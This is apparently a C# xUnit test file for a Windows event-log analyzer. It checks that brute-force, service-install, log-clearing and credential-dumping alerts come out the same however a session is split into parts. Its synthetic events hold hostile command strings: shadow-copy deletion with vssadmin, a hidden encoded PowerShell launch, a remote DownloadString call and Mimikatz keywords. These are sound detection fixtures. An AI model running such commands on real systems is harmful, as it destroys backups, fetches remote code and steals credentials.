using System.IO;
using System.Security;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Infrastructure;
using LogAnalyzer.Infrastructure.Engines;
using LogAnalyzer.Infrastructure.Services;
using LogAnalyzer.UI.ViewModels;
using Xunit;

namespace LogAnalyzer.App.Tests;

/// <summary>
/// Tester T16-2: the rules judged only the newest 20,000 events, so an attack with more ordinary events after it gave no alert. The alerts of a session are made of all its events, which are
/// read in parts, and they are the same however the session was cut.
/// </summary>
public sealed class SessionInPartsTests : IDisposable
{
    private readonly string _dir = Path.Combine(Path.GetTempPath(), "la-parts-" + Guid.NewGuid().ToString("N"));

    public void Dispose()
    {
        Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools();
        try { Directory.Delete(_dir, true); } catch (IOException) { }
    }

    // ───────────── the events ─────────────

    private const string Security = "Microsoft-Windows-Security-Auditing", Scm = "Service Control Manager", PowerShell = "Microsoft-Windows-PowerShell";
    private static readonly DateTime T0 = new(2026, 11, 20, 20, 0, 0, DateTimeKind.Utc);
    private static int _record;

    private static ParsedEvent Event(DateTime at, int id, string provider, string station, params (string Name, string Value)[] data) => new()
    {
        EventId = id, ProviderName = provider, MachineName = station, TimeCreated = at, Message = "",
        XmlData = $"<Event><System><EventRecordID>{Interlocked.Increment(ref _record)}</EventRecordID></System><EventData>{string.Concat(data.Select(d => $"<Data Name='{d.Name}'>{SecurityElement.Escape(d.Value)}</Data>"))}</EventData></Event>",
    };

    private static ParsedEvent Logon(DateTime at, string station, string user, int type, string address, string number) => Event(at, 4624, Security, station,
        ("TargetUserName", user), ("TargetDomainName", "LAB"), ("TargetUserSid", "S-1-5-21-1-2-3-1105"), ("TargetLogonId", number), ("LogonType", type.ToString()), ("IpAddress", address));

    private static ParsedEvent Refused(DateTime at, string station, string user, string address, bool locked = false) => Event(at, 4625, Security, station,
        ("TargetUserName", user), ("TargetDomainName", "LAB"), ("Status", locked ? "0xc0000234" : "0xc000006d"), ("SubStatus", locked ? "0x0" : "0xc000006a"), ("LogonType", "3"), ("IpAddress", address));

    private static ParsedEvent Started(DateTime at, string station, string program, string command) => Event(at, 4688, Security, station,
        ("SubjectUserName", "user"), ("SubjectDomainName", "LAB"), ("NewProcessName", program), ("ParentProcessName", "C:\\Windows\\explorer.exe"), ("CommandLine", command));

    private static ParsedEvent Service(DateTime at, bool inSecurityLog, string station, string name, string command) => inSecurityLog
        ? Event(at, 4697, Security, station, ("SubjectUserName", "user"), ("ServiceName", name), ("ServiceFileName", command), ("ServiceType", "0x10"), ("ServiceStartType", "2"), ("ServiceAccount", "LocalSystem"))
        : Event(at, 7045, Scm, station, ("ServiceName", name), ("ImagePath", command), ("ServiceType", "user mode service"), ("StartType", "auto start"), ("AccountName", "LocalSystem"));

    private static ParsedEvent Script(DateTime at, string station, string text) => Event(at, 4104, PowerShell, station, ("MessageNumber", "1"), ("MessageTotal", "1"), ("ScriptBlockText", text), ("ScriptBlockId", Guid.NewGuid().ToString()));

    /// <summary>A command with a long encoded text: the engine of anomalies observes it.</summary>
    private static ParsedEvent Encoded(DateTime at, string station, Random random)
    {
        var data = new byte[120];
        random.NextBytes(data);
        return Started(at, station, "C:\\Tools\\update.exe", "update.exe --data " + Convert.ToBase64String(data));
    }

    /// <summary>A session as it comes from the database, the oldest first and those without a time before all: attacks and ordinary use mixed, many of them in the same second.</summary>
    private static List<ParsedEvent> Mixed(int seed, int count)
    {
        var random = new Random(seed);
        T Any<T>(params T[] of) => of[random.Next(of.Length)];
        string Station() => Any("LAB-PC", "LAB-PC", "SRV-01", "necunoscută");
        string Account() => Any("ana", "ion", "maria", "operator", "backup");
        string Address() => Any("192.0.2.10", "192.0.2.11", "-");
        string ServiceName() => Any("Actualizare", "Imprimanta", "Copie", "Agent", "Sincronizare", "Inventar", "Ceas");
        string Program() => Any("\\\\192.0.2.10\\ADMIN$\\agent.exe", "C:\\Program Files\\Agent\\agent.exe", "%COMSPEC% /c echo x > \\\\.\\pipe\\y", "\"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe\" --service");
        var at = T0;
        var events = new List<ParsedEvent>();
        while (events.Count < count)
        {
            at = at.AddMilliseconds(Any(0, 0, 200, 400, 1_000, 5_000, 20_000, 60_000, random.Next(400_000)));
            var station = Station();
            switch (random.Next(20))
            {
                case 0 or 1 or 2:   // a series on one account, with the logon after it now and then
                    var (guessed, from) = (Account(), Address());
                    for (int i = random.Next(1, 14); i > 0; i--) events.Add(Refused(at = at.AddMilliseconds(Any(0, 300, 1_000, 30_000)), station, guessed, from, random.Next(8) == 0));
                    if (random.Next(2) == 0) events.Add(Logon(at.AddSeconds(random.Next(900)), station, guessed, 3, from, "0x" + random.Next(4096).ToString("x")));
                    break;
                case 3:   // many accounts from one address
                    var source = Address();
                    for (int i = random.Next(8, 14); i > 0; i--) events.Add(Refused(at = at.AddSeconds(1), station, "cont" + i, source));
                    if (random.Next(2) == 0) events.Add(Logon(at.AddSeconds(30), station, "cont3", 3, source, "0x77"));
                    break;
                case 4 or 5:   // the same logon from two files
                    var logon = Logon(at, station, Account(), Any(2, 3, 10), Address(), "0x" + random.Next(4096).ToString("x"));
                    events.Add(logon);
                    events.Add(new ParsedEvent { EventId = 4624, ProviderName = Security, MachineName = station, TimeCreated = at.AddMilliseconds(random.Next(2) * 10), Message = "", XmlData = System.Text.RegularExpressions.Regex.Replace(logon.XmlData!, "<System>.*</System>", "") });
                    break;
                case 6 or 7:   // a service after a network logon, at most a minute or a little more
                    events.Add(Logon(at, station, Account(), 3, "192.0.2.10", "0x" + random.Next(4096).ToString("x")));
                    events.Add(Service(at.AddSeconds(Any(0, 1, 30, 59, 60, 61, 70)), random.Next(3) == 0, station, ServiceName(), Program()));
                    break;
                case 8 or 9: events.Add(Service(at, random.Next(2) == 0, station, ServiceName(), Program())); break;
                case 10: events.Add(Started(at, station, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")); break;
                case 11: events.Add(Started(at, station, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop -w hidden -enc " + Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes("Get-Date")))); break;
                case 12: events.Add(Script(at, station, Any("$x = 'sekurlsa::logonpasswords'", "(New-Object Net.WebClient).DownloadString('http://192.0.2.10/a')", "Write-Output 'token::elevate'", "Get-ChildItem C:\\"))); break;
                case 13: events.Add(Encoded(at, station, random)); break;
                case 14: events.Add(Started(at, station, "C:\\Temp\\svchost.exe", "svchost.exe -k netsvcs")); break;
                case 15: events.Add(Event(at, Any(1102, 104), "Microsoft-Windows-Eventlog", station, ("SubjectUserName", "user"), ("SubjectDomainName", "LAB"), ("Channel", "System"))); break;
                case 16: events.Add(Event(at, 4732, Security, station, ("MemberName", "CN=" + Account()), ("MemberSid", "S-1-5-21-1-2-3-1105"), ("TargetUserName", "Administrators"), ("TargetSid", "S-1-5-32-544"), ("SubjectUserName", "user"))); break;
                default: events.Add(Started(at, station, "C:\\Windows\\System32\\notepad.exe", "notepad.exe C:\\note.txt")); break;
            }
            if (random.Next(30) == 0) events[^1].TimeCreated = default;
        }
        return events.OrderBy(e => e.TimeCreated).ToList();   // stable, like the database
    }

    /// <summary>Everything an alert says, with the places of its events in <paramref name="events"/>, and how often each rule matched.</summary>
    private static List<string> Told(IReadOnlyList<ParsedEvent> events, AnalysisEngine engine, Func<AnalysisEngine, IEnumerable<DetectedIssue>> analyse)
    {
        var place = new Dictionary<ParsedEvent, int>(ReferenceEqualityComparer.Instance);
        for (int i = 0; i < events.Count; i++) place[events[i]] = i;
        return analyse(engine).Select(a => string.Join(" | ", a.Severity, a.Title, a.MitreTechniqueId, a.MitreTacticName, a.ComplianceTag, a.MatchCount, EventTimeText.Utc(a.CreatedAt), a.Explanation, string.Join(",", a.RelatedEvents.Select(e => place[e]))))
            .Concat(engine.SigmaEngine.Rules.Select(r => $"{r.Title}: {r.MatchCount}")).Concat(engine.YaraEngine.Rules.Select(r => $"{r.Name}: {r.MatchCount}")).ToList();
    }

    // ───────────── the same alerts, however the session was cut ─────────────

    [Theory]
    [InlineData(7)]
    [InlineData(50)]
    [InlineData(1_000)]
    public void A_session_read_in_parts_gives_the_alerts_of_the_session_in_one_piece(int part)
    {
        var titles = new HashSet<string>();
        for (int seed = 1; seed <= 25; seed++)
        {
            var events = Mixed(seed, 60 + seed * 50);
            var newestFirst = Enumerable.Reverse(events).ToList();
            var whole = Told(events, new AnalysisEngine(), e => e.AnalyzeEvents(newestFirst));   // the list as it was given before; not in the order of time, so one part
            Assert.Equal(whole, Told(events, new AnalysisEngine { PartSize = part }, e => e.AnalyzeStored(events)));
            Assert.Equal(Told(events, new AnalysisEngine { PartSize = int.MaxValue }, e => e.AnalyzeEvents(events)), Told(events, new AnalysisEngine { PartSize = part }, e => e.AnalyzeEvents(events)));
            foreach (var line in whole) if (line.Split(" | ") is { Length: > 1 } parts) titles.Add(parts[1]);
        }
        // the sessions hold what can go wrong at a border
        Assert.Superset(new HashSet<string>
        {
            "Parole greșite urmate de o autentificare reușită a aceluiași cont", "Autentificări eșuate repetate pentru același cont", "Autentificări eșuate pe multe conturi, din aceeași sursă",
            "Autentificări eșuate, sub pragul de alertă", "Serviciu nou al cărui program stă într-un folder partajat din rețea", "Serviciu nou instalat în Windows", "Jurnal de evenimente golit (necesită verificare)",
            "Text căutat de regula YARA „Mimikatz_Credential_Dumper_Strings”", "Text codificat sau comprimat în linia de comandă (Entropie Shannon peste 4,8)", "Autentificare Nocturnă (între 01:00 și 05:00)",
        }, titles);
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public void Events_that_do_not_come_in_the_order_of_time_give_the_same_alerts(bool lateInTheList)
    {
        var events = Mixed(3, 400);
        var mixed = lateInTheList ? events.Skip(150).Concat(events.Take(150)).ToList() : events.OrderBy(e => e.EventId).ToList();
        Assert.Equal(Told(mixed, new AnalysisEngine { PartSize = int.MaxValue }, e => e.AnalyzeEvents(mixed)), Told(mixed, new AnalysisEngine { PartSize = 20 }, e => e.AnalyzeEvents(mixed)));
    }

    /// <summary>What is kept of a session that is too large for the memory: the refusals of long ago are judged before the end, each once, and nothing false is said about what came later.</summary>
    [Fact]
    public void With_too_many_events_waiting_a_series_is_told_in_two_and_nothing_is_lost()
    {
        var events = new List<ParsedEvent> { Logon(T0, "LAB-PC", "ana", 2, "-", "0x1") };
        for (int hour = 0; hour < 20; hour++)
            for (int i = 0; i < 8; i++) events.Add(Refused(T0.AddHours(1 + hour).AddSeconds(5 * i), "LAB-PC", "ana", "192.0.2.10"));
        events.Add(Logon(T0.AddHours(60), "LAB-PC", "ana", 3, "192.0.2.10", "0x2"));
        var alerts = new AnalysisEngine { PartSize = 10, WaitingLimit = 50 }.AnalyzeEvents(events).Where(a => a.MitreTechniqueId.StartsWith("T1110", StringComparison.Ordinal)).ToList();
        Assert.NotEmpty(alerts);
        Assert.Equal(160, alerts.Sum(a => a.RelatedEvents.Count(e => e.EventId == 4625)));
        Assert.Equal(160, alerts.SelectMany(a => a.RelatedEvents).Where(e => e.EventId == 4625).Distinct(ReferenceEqualityComparer.Instance).Count());
        Assert.DoesNotContain(alerts, a => a.Explanation.Contains("nu mai are nicio autentificare reușită"));
        // with room for all of them the one series is told whole, with the logon after it
        Assert.Contains("După ele, contul a intrat la", Assert.Single(new AnalysisEngine { PartSize = 10 }.AnalyzeEvents(events), a => a.MitreTechniqueId.StartsWith("T1110", StringComparison.Ordinal)).Explanation);
    }

    /// <summary>On a server every account mistypes its password once: its thousands of later logons would fill the memory, and none of them says anything about that refusal.</summary>
    [Fact]
    public void One_refusal_does_not_keep_all_the_later_logons_of_the_account()
    {
        var logons = new FailedLogons.InParts();
        logons.Add([Refused(T0, "LAB-PC", "ana", "192.0.2.10"), .. Enumerable.Range(1, 5_000).Select(i => Logon(T0.AddMinutes(i), "LAB-PC", "ana", 3, "192.0.2.10", "0x" + i))], 0);
        Assert.InRange(logons.Count, 2, 25);
    }

    [Fact]
    public void The_same_observation_on_very_many_events_is_told_two_hundred_times_and_then_counted()
    {
        var random = new Random(1);
        var observations = new AnomalyDetectionEngine();
        var events = Enumerable.Range(0, 600).Select(i => Encoded(T0.AddMinutes(i), i < 599 ? "LAB-PC" : "SRV-01", random)).Where(e => observations.DetectAnomalies([e]).Count == 1).ToList();   // a few random texts are not mixed enough
        events.RemoveRange(450, events.Count - 451);
        var engine = new AnalysisEngine { PartSize = 100 };
        var observed = engine.AnalyzeEvents(events).Where(a => a.Title.Contains("Entropie")).ToList();
        Assert.Equal(202, observed.Count);
        Assert.Equal(events.Take(200), observed.Take(200).Select(a => Assert.Single(a.RelatedEvents)));
        Assert.Same(events[^1], Assert.Single(observed[200].RelatedEvents));   // the other station has its own
        var others = observed[201];
        Assert.StartsWith("Încă 250 de evenimente: Text codificat sau comprimat", others.Title);
        Assert.Equal((observed[0].Severity, observed[0].MitreTechniqueId, 250), (others.Severity, others.MitreTechniqueId, others.MatchCount));
        Assert.Equal(EventMatches.Cap, others.RelatedEvents.Count);
        Assert.Same(events[449], others.RelatedEvents[^1]);
        // and where there are only two hundred, nothing is added
        Assert.Equal(200, new AnalysisEngine().AnalyzeEvents(events.Take(200)).Count(a => a.Title.Contains("Entropie")));
    }

    [Fact]
    public void A_yara_rule_that_cannot_be_evaluated_is_told_once_for_the_whole_session()
    {
        var events = Enumerable.Range(0, 60).Select(i => Script(T0.AddMinutes(i), "LAB-PC", "Get-ChildItem C:\\ -Depth " + i)).ToList();
        var engine = new AnalysisEngine { PartSize = 7 };
        engine.YaraEngine.Rules.Add(new YaraRule { Name = "Rea", RegexPatterns = ["("] });
        Assert.Single(engine.AnalyzeEvents(events), a => a.Title.Contains("neevaluată") && a.Title.Contains("Rea"));
    }

    // ───────────── the working database ─────────────

    private DatabaseService Database(int page = 10_000)
    {
        var db = new DatabaseService(_dir, Enumerable.Range(1, 32).Select(i => (byte)i).ToArray()) { WholePage = page };
        db.InitializeDatabase();
        return db;
    }

    private static List<string> Alerts(IEnumerable<DetectedIssue> alerts) => alerts.Select(a => $"{a.Severity} | {a.Title} | {a.MitreTechniqueId} | {a.MatchCount} | {a.Explanation} | {string.Join(",", a.RelatedEvents.Select(e => e.XmlData))}").ToList();

    /// <summary>The tester's own case: the attack is the oldest part of the log, and more ordinary events than one analysis used to take came after it.</summary>
    [Fact]
    public void An_attack_older_than_the_newest_twenty_thousand_events_gives_its_alerts()
    {
        var attack = Enumerable.Range(0, 12).Select(i => Refused(T0.AddSeconds(4 * i), "LAB-PC", "operator", "192.0.2.10"))
            .Append(Logon(T0.AddSeconds(90), "LAB-PC", "operator", 3, "192.0.2.10", "0x5a1"))
            .Append(Service(T0.AddSeconds(120), false, "LAB-PC", "Agent", "\\\\192.0.2.10\\ADMIN$\\agent.exe"))
            .Append(Started(T0.AddMinutes(9), "LAB-PC", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"))
            .Append(Event(T0.AddMinutes(12), 1102, "Microsoft-Windows-Eventlog", "LAB-PC", ("SubjectUserName", "operator"), ("SubjectDomainName", "LAB"))).ToList();
        var db = Database();
        db.SaveEvents(attack);
        var alone = SessionRules.Run(db, new AnalysisEngine());
        Assert.Equal(["Critical", "High", "High", "Medium"], alone.Alerts.Select(a => a.Severity));

        db.SaveEvents(Enumerable.Range(0, 20_050).Select(i => Started(T0.AddHours(1).AddSeconds(i), "LAB-PC", "C:\\Windows\\System32\\notepad.exe", "notepad.exe C:\\note.txt")));
        var all = SessionRules.Run(db, new AnalysisEngine());
        Assert.Equal(Alerts(alone.Alerts), Alerts(all.Alerts));
        Assert.Equal(alone.Sigma, all.Sigma);
        Assert.Equal("", all.Scope);
    }

    [Fact]
    public void The_database_gives_all_the_rows_a_page_at_a_time_the_oldest_first()
    {
        var db = Database(page: 7);
        // many rows of the same instant, across several pages; rows without a time; an id nobody asked for
        var rows = Enumerable.Range(0, 100).Select(i => new ParsedEvent { EventId = i % 5 == 4 ? 5379 : 4624, TimeCreated = i % 11 == 0 ? default : T0.AddSeconds(i / 30), MachineName = "LAB-PC", Message = "rândul " + i }).ToList();
        db.SaveEvents(rows.Take(60));
        db.SaveEvents(rows.Skip(60));
        var given = db.GetAllEvents([4624], default).ToList();
        Assert.Equal(Enumerable.Reverse(db.GetEvents(1_000, 0, null!, null!, [4624]).ToList()).Select(e => e.Message), given.Select(e => e.Message));
        Assert.Equal(80, given.Count);
        Assert.Equal(rows.Where(e => e.EventId == 4624).OrderBy(e => e.TimeCreated).Select(e => (e.Message, EventTimeText.Utc(e.TimeCreated))), given.Select(e => (e.Message, EventTimeText.Utc(e.TimeCreated))));
        Assert.Empty(db.GetAllEvents([7045], default));

        db.SaveRegistryArtifacts(Enumerable.Range(0, 25).Select(i => new RegistryArtifact { KeyPath = "HKLM\\Cheia" + i, ValueName = "v", ValueData = i.ToString() }));
        Assert.Equal(Enumerable.Range(0, 25).Select(i => i.ToString()), db.GetAllRegistryArtifacts(default).Select(r => r.ValueData));
    }

    [Fact]
    public void A_reading_in_pages_stops_when_asked_and_never_mixes_two_sets_of_rows()
    {
        var db = Database(page: 10);
        List<ParsedEvent> Rows(string text) => Enumerable.Range(0, 30).Select(i => new ParsedEvent { EventId = 4624, TimeCreated = T0.AddMinutes(i), Message = text }).ToList();
        db.SaveEvents(Rows("primul"));
        using (var stop = new CancellationTokenSource())
        using (var reading = db.GetAllEvents([4624], stop.Token).GetEnumerator())
        {
            for (int i = 0; i < 10; i++) Assert.True(reading.MoveNext());
            stop.Cancel();
            Assert.ThrowsAny<OperationCanceledException>(() => reading.MoveNext());
        }
        using (var reading = db.GetAllEvents([4624], default).GetEnumerator())
        {
            for (int i = 0; i < 10; i++) Assert.True(reading.MoveNext());
            db.ClearDatabase();
            db.SaveEvents(Rows("al doilea"));
            Assert.Throws<IOException>(() => reading.MoveNext());
        }
        Assert.All(db.GetAllEvents([4624], default), e => Assert.Equal("al doilea", e.Message));
    }
}
